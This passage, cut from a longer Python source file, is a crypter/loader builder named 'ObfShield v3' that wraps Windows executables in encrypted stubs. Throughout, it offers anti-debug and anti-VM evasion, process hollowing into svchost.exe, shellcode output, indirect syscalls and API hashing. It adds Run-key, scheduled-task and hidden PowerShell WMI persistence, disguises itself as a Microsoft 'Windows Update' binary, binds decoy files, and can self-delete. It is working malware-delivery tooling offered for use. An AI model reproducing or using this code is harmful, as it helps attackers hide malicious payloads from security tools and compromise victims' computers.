    if(lzss_decompress(buf,g_payload_len,raw,g_payload_raw_len)!=0) wipe_and_exit();
    A(VirtualFree)(buf,0,0x8000);
    wipe(buf,g_payload_len);
    payload=raw; plen=g_payload_raw_len;
#endif
    if(plen<2 || payload[0]!='M' || payload[1]!='Z') wipe_and_exit();
    load_and_run(payload,plen,CFG_HOST_MODE==1);
    wipe(payload,plen);
    A(ExitProcess)(0);
}

/* no-CRT entry (linked with -nostdlib -Wl,-e,EntryPoint) */
#if CFG_HOST_MODE != 2 && CFG_HOST_MODE != 3
__attribute__((noreturn)) void EntryPoint(void){
    stub_main();
    for(;;){}
}
#elif CFG_HOST_MODE == 2
/* DLL mode */
typedef uint32_t (WINAPI *pDllEntry)(void*,uint32_t,void*);
__attribute__((stdcall)) int DllEntry(void* h, uint32_t reason, void* res){
    (void)h; (void)res;
    if(reason==1) stub_main();
    return 1;
}
#else
/* PIC shellcode mode: call/pop base, encrypted blob follows immediately after this code */
__attribute__((noreturn)) void PicStart(void){
    uptr ip;
#if OS64
    __asm__ __volatile__("call 1f\n\t1: pop %0" : "=r"(ip));
#else
    __asm__ __volatile__("call 1f\n\t1: pop %0" : "=r"(ip));
#endif
    /* builder patches __BLOB_GAP__ to exact byte distance from ip to blob start */
    const unsigned char* blob=(const unsigned char*)(ip + __BLOB_GAP__);
    (void)blob;
    stub_main();
    for(;;){}
}
#endif


'''

# =============================================================
# API / syscall manifests
# =============================================================
API_MOD_NAMES = {
    'KERNEL32': 'KERNEL32.DLL',
    'ADVAPI32': 'ADVAPI32.DLL',
    'USER32':   'USER32.DLL',
    'IPHLPAPI': 'IPHLPAPI.DLL',
}
API_LIST = [
    ('KERNEL32','GetLastError'), ('KERNEL32','CreateMutexA'), ('KERNEL32','CreateProcessA'),
    ('KERNEL32','CreateFileA'), ('KERNEL32','WriteFile'), ('KERNEL32','CloseHandle'),
    ('KERNEL32','CopyFileA'), ('KERNEL32','DeleteFileA'), ('KERNEL32','SetFileAttributesA'),
    ('KERNEL32','GetModuleFileNameA'), ('KERNEL32','GetEnvironmentVariableA'), ('KERNEL32','CreateDirectoryA'),
    ('KERNEL32','Sleep'), ('KERNEL32','GetTickCount'), ('KERNEL32','QueryPerformanceFrequency'),
    ('KERNEL32','QueryPerformanceCounter'), ('KERNEL32','IsDebuggerPresent'), ('KERNEL32','CheckRemoteDebuggerPresent'),
    ('KERNEL32','CreateToolhelp32Snapshot'), ('KERNEL32','Process32First'), ('KERNEL32','Process32Next'),
    ('KERNEL32','Module32First'), ('KERNEL32','Module32Next'), ('KERNEL32','GetCurrentProcessId'),
    ('KERNEL32','GetSystemInfo'), ('KERNEL32','GetComputerNameA'), ('KERNEL32','VirtualAlloc'),
    ('KERNEL32','VirtualFree'), ('KERNEL32','VirtualProtect'), ('KERNEL32','FlushInstructionCache'),
    ('KERNEL32','AddVectoredExceptionHandler'), ('KERNEL32','LoadLibraryA'), ('KERNEL32','GetProcAddress'),
    ('KERNEL32','ExitProcess'), ('KERNEL32','GlobalMemoryStatusEx'), ('KERNEL32','GetDiskFreeSpaceExA'),
    ('KERNEL32','SetProcessMitigationPolicy'),
    ('ADVAPI32','RegOpenKeyExA'), ('ADVAPI32','RegSetValueExA'), ('ADVAPI32','RegQueryValueExA'), ('ADVAPI32','RegCloseKey'),
    ('USER32','GetCursorPos'), ('USER32','GetSystemMetrics'),
    ('IPHLPAPI','GetAdaptersInfo'),
]
SYS_LIST = [
    'NtQueryInformationProcess', 'NtAllocateVirtualMemory', 'NtWriteVirtualMemory',
    'NtReadVirtualMemory', 'NtProtectVirtualMemory', 'NtUnmapViewOfSection',
    'NtResumeThread', 'NtGetContextThread', 'NtSetContextThread', 'NtSuspendThread',
]

MOD_HASH_NTDLL = ror13('NTDLL.DLL')

MODES = {'inprocess': 0, 'hollowing': 1, 'dll': 2, 'shellcode': 3}
PERSIST_BITS = {'run': 1, 'schtasks': 2, 'startup': 4, 'service': 8, 'wmi': 16}

DEFAULT_FLAGS = {
    'anti_debug': True, 'anti_vm': True, 'anti_analysis': True, 'anti_dump': True,
    'delay': True, 'indirect_syscall': True, 'api_hashing': True, 'block_dll': True,
    'veh_vault': True, 'persistence': False, 'melt': False, 'mutex': True,
    'binder': False, 'encryption': True, 'compression': True, 'obfuscation': True,
}
DEFAULT_OPTS = {
    'mode': 'inprocess',
    'host': 'C:\\Windows\\System32\\svchost.exe',
    'drop_path': '',              # empty => %APPDATA%\Microsoft\Windows\svchost.exe
    'run_value': '',              # empty => random "WindowsUpdateSvcXXXX"
    'task_name': '',              # empty => random
    'persist_methods': ['run', 'schtasks', 'startup'],
    'bind_files': [],             # list of file paths
    'bind_exec': False,
    'donor_exe': '',              # icon + version info donor
    'custom_company': '', 'custom_product': '', 'custom_desc': '',
}

# =============================================================
# Compiler / resource / stub patching
# =============================================================

def find_compiler(arch):
    names = ['x86_64-w64-mingw32-gcc'] if arch == 'x64' else ['i686-w64-mingw32-gcc']
    for n in names:
        if shutil.which(n):
            return n
    raise FileNotFoundError(f'missing {names[0]} (install mingw-w64)')

def find_windres(arch):
    n = 'x86_64-w64-mingw32-windres' if arch == 'x64' else 'i686-w64-mingw32-windres'
    return n if shutil.which(n) else None

def make_resources(td, arch, ico, meta, opts):
    wr = find_windres(arch)
    if not wr or (not ico and not meta and not any([opts.get('custom_company'), opts.get('custom_product'), opts.get('custom_desc')])):
        return None
    rc = td / 'res.rc'
    lines = []
    if ico:
        (td / 'donor.ico').write_bytes(ico)
        lines.append('1 ICON "donor.ico"')
    company = opts.get('custom_company') or meta.get('CompanyName', 'Microsoft Corporation')
    product = opts.get('custom_product') or meta.get('ProductName', 'Windows Update Service')
    desc    = opts.get('custom_desc') or meta.get('FileDescription', 'Windows Update Helper')
    legal   = meta.get('LegalCopyright', 'Copyright (C) Microsoft Corporation. All rights reserved.')
    orig    = meta.get('OriginalFilename', 'svchost.exe')
    def esc(s):
        return s.replace('\\', '\\\\').replace('"', '\\"')
    lines.append('VS_VERSION_INFO VERSIONINFO')
    lines.append(' FILEVERSION 10,0,19041,1')
    lines.append(' PRODUCTVERSION 10,0,19041,1')
    lines.append(' FILEFLAGSMASK 0x3fL')
    lines.append(' FILEFLAGS 0x0L')
    lines.append(' FILEOS 0x40004L')
    lines.append(' FILETYPE 0x1L')
    lines.append(' FILESUBTYPE 0x0L')
    lines.append('BEGIN')
    lines.append('  BLOCK "StringFileInfo"')
    lines.append('  BEGIN')
    lines.append('    BLOCK "040904b0"')
    lines.append('    BEGIN')
    lines.append(f'      VALUE "CompanyName", "{esc(company)}"')
    lines.append(f'      VALUE "FileDescription", "{esc(desc)}"')
    lines.append('      VALUE "FileVersion", "10.0.19041.1"')
    lines.append(f'      VALUE "InternalName", "{esc(orig)}"')
    lines.append(f'      VALUE "LegalCopyright", "{esc(legal)}"')
    lines.append(f'      VALUE "OriginalFilename", "{esc(orig)}"')
    lines.append(f'      VALUE "ProductName", "{esc(product)}"')
    lines.append('      VALUE "ProductVersion", "10.0.19041.1"')
    lines.append('    END')
    lines.append('  END')
    lines.append('  BLOCK "VarFileInfo"')
    lines.append('  BEGIN')
    lines.append('    VALUE "Translation", 0x409, 1200')
    lines.append('  END')
    lines.append('END')
    rc.write_text('\n'.join(lines), encoding='utf-8')
    obj = td / 'res.o'
    r = subprocess.run([wr, '-I', str(td), '-O', 'coff', '-o', str(obj), str(rc)],
                       capture_output=True, text=True)
    if r.returncode != 0:
        print('[!] resource compile failed:', r.stderr.strip())
        return None
    return obj

def patch_stub(payload, raw_len, key, nonce, flags, opts, arch, blob_gap=0):
    rng = secrets.SystemRandom()
    s = STUB_TEMPLATE
    # config flags
    mode = MODES[opts.get('mode', 'inprocess')]
    has_persist = bool(flags['persistence']) and bool(opts.get('persist_methods'))
    pmask = 0
    for m in opts.get('persist_methods', []):
        pmask |= PERSIST_BITS.get(m, 0)
    cfg = {
        'anti_debug': flags['anti_debug'], 'anti_vm': flags['anti_vm'],
        'anti_analysis': flags['anti_analysis'], 'anti_dump': flags['anti_dump'],
        'delay': flags['delay'], 'indirect_syscall': flags['indirect_syscall'] and arch == 'x64',
        'api_hashing': flags['api_hashing'], 'block_dll': flags['block_dll'],
        'veh_vault': flags['veh_vault'] and mode in (0, 2, 3),
        'persistence': has_persist, 'melt': flags['melt'] and has_persist,
        'mutex': flags['mutex'], 'binder': flags['binder'] and bool(opts.get('bind_files')),
        'encryption': flags['encryption'], 'compression': flags['compression'],
        'host_mode': mode,
    }
    for k, v in cfg.items():
        val = str(v) if k == 'host_mode' else ('1' if v else '0')
        s = s.replace('__CFG_' + k.upper() + '__', val)

    s = s.replace('__CFG_OEP_RVA__', '0x1000').replace('__CFG_IMAGE_SIZE__', '0x4000')
    s = s.replace('__CFG_IMAGE_BASE__', '0x400000')
    s = s.replace('__PAYLOAD_BYTES__', c_array(payload))
    s = s.replace('__PAYLOAD_LEN__', str(len(payload)))
    s = s.replace('__PAYLOAD_RAW_LEN__', str(raw_len))
    s = s.replace('__KEY_BYTES__', ','.join(f'0x{b:02X}' for b in key))
    s = s.replace('__NONCE_BYTES__', ','.join(f'0x{b:02X}' for b in nonce))

    host = opts.get('host') or 'C:\\Windows\\System32\\svchost.exe'
    drop = opts.get('drop_path') or '%APPDATA%\\Microsoft\\Windows\\svchost.exe'
    rval = opts.get('run_value') or ('WindowsUpdateSvc' + ''.join(rng.choice('abcdefghijklmnopqrstuvwxyz') for _ in range(4)))
    task = opts.get('task_name') or ('WindowsUpdateTask' + ''.join(rng.choice('0123456789abcdef') for _ in range(4)))
    mtx  = 'Global\\ObS_' + secrets.token_hex(8)
    wmi  = ('powershell -NoP -W Hidden -C "$f=\'ObS_' + secrets.token_hex(4) + '\';'
            '$q=\'SELECT * FROM __InstanceCreationEvent WITHIN 60 WHERE TargetInstance ISA \\"Win32_LogicalDisk\\"\';'
            'Register-WmiEvent -Query $q -Action {Start-Process -WindowStyle Hidden \'%s\'}" >nul 2>&1')
    strs = {'host': host, 'drop': drop, 'runval': rval, 'task': task,
            'mutex': mtx, 'bind': '', 'bindname': '', 'wmi': wmi}
    for name, val in strs.items():
        enc, ln, sk = obf_string(val)
        s = s.replace('__STR_' + name.upper() + '__', enc)
        s = s.replace('__KEY_' + name.upper() + '__', str(sk))

    s = s.replace('__PERSIST_MASK__', str(pmask))
    s = s.replace('__CUSTOM_MASK__', '1' if opts.get('drop_path') else '0')

    # polymorphic API order
    apis = API_LIST[:]
    rng.shuffle(apis)
    s = s.replace('__API_ENUM__', ',\n    '.join('API_' + n for _, n in apis))
    s = s.replace('__API_HASHES__', ','.join('0x%08Xu' % ror13(n) for _, n in apis))
    s = s.replace('__API_MODS__', ','.join('0x%08Xu' % ror13(API_MOD_NAMES[m]) for m, _ in apis))
    s = s.replace('__SYS_ENUM__', ',\n    '.join('SYS_' + n for n in SYS_LIST))
    s = s.replace('__SYS_HASHES__', ','.join('0x%08Xu' % ror13('Zw' + n[2:]) for n in SYS_LIST))
    s = s.replace('__CFG_SYS_COUNT__', str(len(SYS_LIST)))
    s = s.replace('__MOD_HASH_NTDLL__', str(MOD_HASH_NTDLL))

    # binder table
    binds = opts.get('bind_files', []) if cfg['binder'] else []
    decls, tbl = [], []
    for idx, path in enumerate(binds):
        p = Path(path)
        if not p.exists():
            raise FileNotFoundError('bound file missing: ' + path)
        b = p.read_bytes()
        if cfg['encryption']:
            b = chacha20_xor(b, key, nonce, 1000 + idx * 10000000)
        nm = p.name.replace('\\', '\\\\').replace('"', '\\"')
        decls.append('static const unsigned char g_bind_data_%d[] = {\n%s\n};' % (idx, c_array(b)))
        tbl.append('    {"%s", %d, %d, %d, g_bind_data_%d}' % (
            nm, len(p.name), len(b), 1 if opts.get('bind_exec') else 0, idx))
    s = s.replace('__BIND_COUNT__', str(len(tbl)))
    bind_table = ('\n'.join(decls) + '\nstatic const BoundFile g_binds[] = {\n' +
                  ',\n'.join(tbl) + '\n};') if tbl else 'static const BoundFile g_binds[1] = {{0,0,0,0,0}};'
    s = s.replace('__BIND_TABLE__', bind_table)

    if flags['obfuscation']:
        n_poly = 4 + rng.randint(0, 5)
        n = 0
        pj = []
        for i in range(n_poly):
            a = rng.randint(0x1000, 0x7FFFFFFF)
            b = rng.randint(3, 97)
            c = rng.randint(1, 31)
            pj.append(f'''static volatile uint32_t jnk_{i}(uint32_t x){{
    uint32_t y=(x^{a})+{b};
    y=(y<<{c})|(y>>(32-{c}));
    if((y&{rng.randint(1,255)})=={rng.randint(0,255)}) y^={rng.randint(1,0xFFFF)};
    return y^{a};
}}''')
            n += 1
        s = s.replace('__POLY_JUNK__', '\n'.join(pj))
        s = s.replace('__POLY_CALL__',
            '    volatile uint32_t _pj=' + '^'.join(f'jnk_{i}(0)' for i in range(n)) + '; (void)_pj;')
    else:
        s = s.replace('__POLY_JUNK__', '').replace('__POLY_CALL__', '')
    s = s.replace('__BLOB_GAP__', str(blob_gap))
    return s

def strip_empty_imports(path):
    """Some toolchains emit a .idata section with only a zero terminator descriptor.
    Clear the PE Import Directory entry when it contains no real imports."""
    data = bytearray(Path(path).read_bytes())
    try:
        info = pe_info(data)
        rva, sz = info['data_dirs'][1]
        if rva and sz:
            off = _rva_to_off(data, info, rva)
            if off is not None and off + sz <= len(data) and not any(data[off:off+sz]):
                struct.pack_into('<II', data, info['dd_off'] + 8, 0, 0)
                Path(path).write_bytes(bytes(data))
    except Exception:
        pass

def compile_stub(src, out_path, arch, mode, res_obj=None, pic=False):
    cc = find_compiler(arch)
    cmd = [cc, '-Os', '-s', '-fno-builtin', '-fno-stack-protector',
           '-ffunction-sections', '-fdata-sections', '-Wl,--gc-sections', '-nostdlib']
    if mode == 'dll':
        cmd += ['-shared', '-Wl,-e,DllEntry', '-Wl,--subsystem,windows']
    elif pic:
        cmd += ['-fPIC', '-Wl,-e,PicStart', '-Wl,--image-base=0']
    else:
        cmd += ['-Wl,-e,EntryPoint', '-Wl,--subsystem,windows']
    cmd += ['-o', str(out_path), str(src)]
    if res_obj:
        cmd.append(str(res_obj))
    r = subprocess.run(cmd, capture_output=True, text=True)
    if r.returncode != 0:
        raise RuntimeError('stub compile failed:\n' + r.stderr[-3000:])
    strip_empty_imports(out_path)
    return cmd

# =============================================================
# Main protect pipeline
# =============================================================

def protect_exe(input_path, output_path, flags, opts):
    data = Path(input_path).read_bytes()
    info = pe_info(data)
    arch = info['arch']
    mode = MODES[opts.get('mode', 'inprocess')]
    print(f'[*] input: {input_path} ({len(data)} bytes, {arch}, mode={opts.get("mode","inprocess")})')

    raw = data
    raw_len = len(raw)
    payload = raw
    if flags['compression']:
        payload = lzss_compress(raw)
        print(f'[*] LZSS: {len(payload)} bytes ({len(payload)*100//max(1,raw_len)}%)')
    key = secrets.token_bytes(32) if flags['encryption'] else b'\x00' * 32
    nonce = secrets.token_bytes(12) if flags['encryption'] else b'\x00' * 12
    if flags['encryption']:
        payload = chacha20_xor(payload, key, nonce, 1)

    ico, meta = (None, {})
    if opts.get('donor_exe') and Path(opts['donor_exe']).exists():
        try:
            ico, meta = extract_donor_resources(opts['donor_exe'])
            print(f'[*] donor resources: icon={bool(ico)} version_fields={len(meta)}')
        except Exception as e:
            print('[!] donor parse failed:', e)

    with tempfile.TemporaryDirectory() as td:
        td = Path(td)
        res = make_resources(td, arch, ico, meta, opts)
        src = td / 'stub.c'
        out = Path(output_path)

        if mode == 3:  # PIC shellcode, 2-pass gap resolution
            gap = 0
            blob = b''
            for _ in range(2):
                src.write_text(patch_stub(payload, raw_len, key, nonce, flags, opts, arch, gap))
                tmp_exe = td / 'pic.exe'
                compile_stub(src, tmp_exe, arch, 'shellcode', res, pic=True)
                objc = 'x86_64-w64-mingw32-objcopy' if arch == 'x64' else 'i686-w64-mingw32-objcopy'
                flat = td / 'pic.bin'
                subprocess.run([objc, '-O', 'binary', str(tmp_exe), str(flat)], check=True)
                blob = flat.read_bytes()
                # find `call rel32; pop reg` (E8 00 00 00 00 59/58)
                call_off = None
                for i in range(len(blob) - 5):
                    if blob[i] == 0xE8 and blob[i+1:i+5] == b'\x00\x00\x00\x00' and blob[i+5] in (0x59, 0x58):
                        call_off = i
                        break
                if call_off is None:
                    raise RuntimeError('PIC call/pop mark not found')
                gap = len(blob) - (call_off + 5)
            out.write_bytes(blob + payload)
            print(f'[*] shellcode: {len(blob)} stub + {len(payload)} encrypted blob')
        else:
            src.write_text(patch_stub(payload, raw_len, key, nonce, flags, opts, arch))
            compile_stub(src, out, arch, opts.get('mode', 'inprocess'), res)

    return {
        'arch': arch, 'mode': opts.get('mode', 'inprocess'),
        'input_size': len(data), 'output_size': out.stat().st_size,
        'key_sha256': hashlib.sha256(key).hexdigest()[:16],
        'nonce': nonce.hex(),
        'flags': ','.join(k for k, v in flags.items() if v),
    }

# =============================================================
# Profiles
# =============================================================

def save_profile(path, flags, opts):
    Path(path).write_text(json.dumps({'flags': flags, 'opts': opts}, indent=2), encoding='utf-8')
    print(f'[+] saved profile: {path}')

def load_profile(path):
    d = json.loads(Path(path).read_text(encoding='utf-8'))
    flags = dict(DEFAULT_FLAGS); flags.update(d.get('flags', {}))
    opts = dict(DEFAULT_OPTS); opts.update(d.get('opts', {}))
    return flags, opts

# =============================================================
# CLI
# =============================================================

def build_arg_parser():
    ap = argparse.ArgumentParser(
        description='ObfShield v3 - PE obfuscation / evasion / anti-debug / anti-VM / persistence builder',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog='''examples:
  python3 obfshield.py payload.exe -o protected.exe --all
  python3 obfshield.py payload.exe --all --mode hollowing --donor legit.exe
  python3 obfshield.py payload.exe --all --persist-methods run,schtasks,wmi --drop-path "%APPDATA%\\\\Update\\\\svc.exe"
  python3 obfshield.py payload.exe --all --bind extra.pdf --bind-exec
  python3 obfshield.py payload.exe --all --mode shellcode -o loader.bin
  python3 obfshield.py --save-profile stealth.json --all --no-veh-vault
  python3 obfshield.py payload.exe --profile stealth.json
  python3 obfshield.py --gui
''')
    ap.add_argument('input', nargs='?', help='Input Windows EXE / DLL (x86 or x64)')
    ap.add_argument('-o', '--output', default=None, help='Output protected file')
    ap.add_argument('--gui', action='store_true', help='Launch GUI')

    # core feature switches (v2 compatible)
    ap.add_argument('--anti-debug', action='store_true')
    ap.add_argument('--anti-vm', action='store_true')
    ap.add_argument('--anti-analysis', action='store_true')
    ap.add_argument('--anti-dump', action='store_true')
    ap.add_argument('--delay', action='store_true')
    ap.add_argument('--persistence', action='store_true')
    ap.add_argument('--encryption', action='store_true')
    ap.add_argument('--obfuscation', action='store_true')
    ap.add_argument('--compression', action='store_true')
    ap.add_argument('--melt', action='store_true')
    ap.add_argument('--all', action='store_true', help='Enable all protection features')

    # v3 feature switches
    ap.add_argument('--indirect-syscall', action='store_true', help='x64 indirect syscalls + SSN derivation')
    ap.add_argument('--api-hashing', action='store_true', help='ROR13 PEB/LDR API hashing (no IAT)')
    ap.add_argument('--block-dll', action='store_true', help='Block unsigned DLL injection mitigation')
    ap.add_argument('--veh-vault', action='store_true', help='Per-page encrypted VEH vault')
    ap.add_argument('--mutex', action='store_true', help='Single-instance global mutex')
    ap.add_argument('--binder', action='store_true', help='Bind extra files (implies --bind)')

    # negative switches (for --all)
    for name in ['anti-debug', 'anti-vm', 'anti-analysis', 'anti-dump', 'delay', 'persistence',
                 'encryption', 'obfuscation', 'compression', 'melt', 'indirect-syscall',
                 'api-hashing', 'block-dll', 'veh-vault', 'mutex']:
        ap.add_argument('--no-' + name, action='store_true', help='Force-disable ' + name)

    # modes / options
    ap.add_argument('--mode', choices=sorted(MODES), default=None,
                    help='inprocess (default), hollowing, dll, shellcode')
    ap.add_argument('--host', default=None, help='Suspended host EXE for hollowing mode')
    ap.add_argument('--drop-path', default=None, help='Custom install path (supports %%APPDATA%%)')
    ap.add_argument('--run-value', default=None, help='HKCU Run value name')
    ap.add_argument('--task-name', default=None, help='schtasks / WMI task name')
    ap.add_argument('--persist-methods', default=None,
                    help='Comma list: run,schtasks,startup,service,wmi')
    ap.add_argument('--bind', action='append', default=[], metavar='FILE', help='Bind file (repeatable)')
    ap.add_argument('--bind-exec', action='store_true', help='Execute bound files')
    ap.add_argument('--donor', default=None, help='Donor EXE to clone icon + version info from')
    ap.add_argument('--company', default=None, help='Override version info CompanyName')
    ap.add_argument('--product', default=None, help='Override version info ProductName')
    ap.add_argument('--desc', default=None, help='Override version info FileDescription')

    # profiles
    ap.add_argument('--save-profile', default=None, help='Write JSON profile of selected options')
    ap.add_argument('--profile', default=None, help='Load JSON profile')
    return ap

def main(argv=None):
    ap = build_arg_parser()
    args = ap.parse_args(argv)

    if args.gui or (args.input is None and not args.save_profile and not args.profile):
        try:
            launch_gui()
        except Exception as e:
            print('[-] GUI unavailable:', e)
            ap.print_help()
        return 0

    flags = dict(DEFAULT_FLAGS)
    opts = dict(DEFAULT_OPTS)
    if args.profile:
        flags, opts = load_profile(args.profile)

    enable = {
        'anti_debug': args.anti_debug, 'anti_vm': args.anti_vm,
        'anti_analysis': args.anti_analysis, 'anti_dump': args.anti_dump,
        'delay': args.delay, 'persistence': args.persistence,
        'encryption': args.encryption, 'obfuscation': args.obfuscation,
        'compression': args.compression, 'melt': args.melt,
        'indirect_syscall': args.indirect_syscall, 'api_hashing': args.api_hashing,
        'block_dll': args.block_dll, 'veh_vault': args.veh_vault,
        'mutex': args.mutex, 'binder': args.binder or bool(args.bind),
    }
    if args.all:
        for k in enable:
            enable[k] = True
    # if no explicit switches and no profile, turn on safe defaults
    if not any(enable.values()) and not args.profile:
        flags['encryption'] = flags['obfuscation'] = flags['compression'] = True
    for k, v in enable.items():
        if v:
            flags[k] = True
    for name in ['anti-debug', 'anti-vm', 'anti-analysis', 'anti-dump', 'delay', 'persistence',
                 'encryption', 'obfuscation', 'compression', 'melt', 'indirect-syscall',
                 'api-hashing', 'block-dll', 'veh-vault', 'mutex']:
        if getattr(args, 'no_' + name.replace('-', '_')):
            flags[name.replace('-', '_')] = False

    if args.mode: opts['mode'] = args.mode
    if args.host: opts['host'] = args.host
    if args.drop_path: opts['drop_path'] = args.drop_path
    if args.run_value: opts['run_value'] = args.run_value
    if args.task_name: opts['task_name'] = args.task_name
    if args.persist_methods:
        methods = [m.strip() for m in args.persist_methods.split(',') if m.strip()]
        bad = [m for m in methods if m not in PERSIST_BITS]
        if bad:
            ap.error('unknown persist method: ' + ','.join(bad))
        opts['persist_methods'] = methods
    if args.bind: opts['bind_files'] = args.bind
    if args.bind_exec: opts['bind_exec'] = True
    if args.donor: opts['donor_exe'] = args.donor
    if args.company: opts['custom_company'] = args.company
    if args.product: opts['custom_product'] = args.product
    if args.desc: opts['custom_desc'] = args.desc

    if args.save_profile:
        save_profile(args.save_profile, flags, opts)
        if args.input is None:
            return 0

    inp = Path(args.input)
    if not inp.exists():
        print('[-] input not found:', inp)
        return 1
    mode = opts['mode']
    def_out = {'inprocess': '.protected.exe', 'hollowing': '.hollow.exe',
               'dll': '.protected.dll', 'shellcode': '.bin'}[mode]
    out = Path(args.output) if args.output else inp.with_suffix(def_out)

    try:
        info = protect_exe(inp, out, flags, opts)
    except Exception as e:
        print('[-] build failed:', e)
        return 1
    print('[+] done')
    print(f"    arch:        {info['arch']}")
    print(f"    mode:        {info['mode']}")
    print(f"    in:          {info['input_size']} bytes")
    print(f"    out:         {info['output_size']} bytes -> {out}")
    print(f"    key sha256:  {info['key_sha256']}...")
    print(f"    nonce:       {info['nonce']}")
    print('    flags:       ' + ','.join(k for k, v in flags.items() if v))
    return 0

# =============================================================
# GUI (tkinter)
# =============================================================

def launch_gui():
    import tkinter as tk
    from tkinter import ttk, filedialog, messagebox

    root = tk.Tk()
    root.title('ObfShield v3 - PE Protector / Evasion Suite')
    root.geometry('940x720')
    root.minsize(860, 660)

    flags = dict(DEFAULT_FLAGS)
    flags['persistence'] = False
    opts = dict(DEFAULT_OPTS)
    opts['persist_methods'] = ['run', 'schtasks', 'startup']

    var_in = tk.StringVar()
    var_out = tk.StringVar()
    var_status = tk.StringVar(value='ready')
    toggles = {}

    nb = ttk.Notebook(root)
    nb.pack(fill='both', expand=True, padx=10, pady=8)

    def section(parent, title):
        f = ttk.LabelFrame(parent, text=title, padding=8)
        f.pack(fill='x', padx=8, pady=6)
        return f

    def add_check(parent, key, label, desc=''):
        v = tk.BooleanVar(value=flags.get(key, False))
        toggles[key] = v
        row = ttk.Frame(parent)
        row.pack(fill='x', pady=2)
        ttk.Checkbutton(row, text=label, variable=v, width=30,
                        command=lambda: sync()).pack(side='left')
        if desc:
            ttk.Label(row, text=desc, foreground='#666').pack(side='left')

    def add_entry(parent, label, var, width=48):
        row = ttk.Frame(parent)
        row.pack(fill='x', pady=3)
        ttk.Label(row, text=label, width=18).pack(side='left')
        ttk.Entry(row, textvariable=var, width=width).pack(side='left', fill='x', expand=True)
        return row

    # ---- Tab 1: Build ----
    t1 = ttk.Frame(nb); nb.add(t1, text='Build')
    f = section(t1, 'Files')
    r = ttk.Frame(f); r.pack(fill='x', pady=3)
    ttk.Label(r, text='Input EXE / DLL', width=18).pack(side='left')
    ttk.Entry(r, textvariable=var_in).pack(side='left', fill='x', expand=True)
    ttk.Button(r, text='Browse...', command=lambda: var_in.set(filedialog.askopenfilename(
        filetypes=[('Windows PE', '*.exe *.dll'), ('All', '*.*')]) or var_in.get())).pack(side='left', padx=4)
    r = ttk.Frame(f); r.pack(fill='x', pady=3)
    ttk.Label(r, text='Output', width=18).pack(side='left')
    ttk.Entry(r, textvariable=var_out).pack(side='left', fill='x', expand=True)
    ttk.Button(r, text='Browse...', command=lambda: var_out.set(filedialog.asksaveasfilename(
        defaultextension='.exe') or var_out.get())).pack(side='left', padx=4)

    f = section(t1, 'Output mode')
    var_mode = tk.StringVar(value=opts['mode'])
    mrow = ttk.Frame(f); mrow.pack(fill='x')
    for m, txt in [('inprocess', 'In-process EXE'), ('hollowing', 'Process hollowing'),
                   ('dll', 'DLL'), ('shellcode', 'PIC shellcode')]:
        ttk.Radiobutton(mrow, text=txt, value=m, variable=var_mode).pack(side='left', padx=10)

    f = section(t1, 'Quick presets')
    prow = ttk.Frame(f); prow.pack(fill='x')
    def preset(name, on):
        for k, v in toggles.items():
            v.set(k in on if on is not None else True)
    ttk.Button(prow, text='All', command=lambda: preset('all', None)).pack(side='left', padx=4)
    ttk.Button(prow, text='Stealth (no persist)', command=lambda: preset('stealth', {
        'anti_debug','anti_vm','anti_analysis','anti_dump','delay','encryption',
        'obfuscation','compression','indirect_syscall','api_hashing','block_dll',
        'veh_vault','mutex'})).pack(side='left', padx=4)
    ttk.Button(prow, text='Minimal', command=lambda: preset('min', {
        'encryption','obfuscation','compression'})).pack(side='left', padx=4)
    ttk.Button(prow, text='Load profile', command=do_load_profile).pack(side='left', padx=4)
    ttk.Button(prow, text='Save profile', command=do_save_profile).pack(side='left', padx=4)

    # ---- Tab 2: Evasion ----
    t2 = ttk.Frame(nb); nb.add(t2, text='Evasion')
    f = section(t2, 'Anti-debug / anti-VM / anti-analysis')
    add_check(f, 'anti_debug', 'Anti-debug', 'IsDebuggerPresent, PEB, NtQueryInformationProcess, QPC')
    add_check(f, 'anti_vm', 'Anti-VM', 'CPUID, RAM/CPU/disk/screen, processes, drivers, BIOS, MAC OUI')
    add_check(f, 'anti_analysis', 'Anti-analysis', 'sleep fast-forward, cursor idle, parent process')
    add_check(f, 'anti_dump', 'Anti-dump', 'wipe PE headers after mapping')
    add_check(f, 'delay', 'Delay gate', 'jittered sleep + fast-forward check')
    f = section(t2, 'Advanced evasion')
    add_check(f, 'indirect_syscall', 'Indirect syscalls (x64)', 'SSN sort + 0F05C3 gadget in ntdll')
    add_check(f, 'api_hashing', 'API hashing', 'ROR13 PEB/LDR resolve, empty IAT, shuffled order')
    add_check(f, 'block_dll', 'Block DLL injection', 'ProcessSignaturePolicy MicrosoftSignedOnly')
    add_check(f, 'veh_vault', 'VEH page vault', 'per-page ChaCha20 + NOACCESS + VEH decrypt')
    add_check(f, 'mutex', 'Global mutex', 'single-instance guard')
    add_check(f, 'obfuscation', 'Polymorphic junk', 'per-build opaque predicates + string XOR')

    # ---- Tab 3: Payload / Persistence ----
    t3 = ttk.Frame(nb); nb.add(t3, text='Payload / Persistence')
    f = section(t3, 'Payload crypto')
    add_check(f, 'encryption', 'ChaCha20 encryption', 'random per-build key + nonce')
    add_check(f, 'compression', 'LZSS compression', 'compress before encrypt')
    add_check(f, 'binder', 'Binder', 'drop extra files at runtime')
    f = section(t3, 'Persistence')
    add_check(f, 'persistence', 'Enable persistence', 'opt-in')
    add_check(f, 'melt', 'Melt original', 'self-delete after copy')
    var_pm = {m: tk.BooleanVar(value=m in opts['persist_methods']) for m in PERSIST_BITS}
    pmrow = ttk.Frame(f); pmrow.pack(fill='x', pady=4)
    for m in PERSIST_BITS:
        ttk.Checkbutton(pmrow, text=m, variable=var_pm[m]).pack(side='left', padx=8)
    add_entry(f, 'Drop path', var_drop := tk.StringVar(value=opts['drop_path']))
    add_entry(f, 'Run value', var_run := tk.StringVar(value=opts['run_value']))
    add_entry(f, 'Task name', var_task := tk.StringVar(value=opts['task_name']))
    var_bind_exec = tk.BooleanVar(value=opts['bind_exec'])
    ttk.Checkbutton(f, text='Execute bound files', variable=var_bind_exec).pack(anchor='w', pady=2)
    brow = ttk.Frame(f); brow.pack(fill='x', pady=3)
    var_bind_files = tk.StringVar(value='')
    ttk.Label(brow, text='Bind files', width=18).pack(side='left')
    ttk.Entry(brow, textvariable=var_bind_files).pack(side='left', fill='x', expand=True)
    ttk.Button(brow, text='Add...', command=lambda: var_bind_files.set(
        ', '.join([x for x in var_bind_files.get().split(', ') if x] +
                  [p for p in filedialog.askopenfilenames() if p]))).pack(side='left', padx=4)

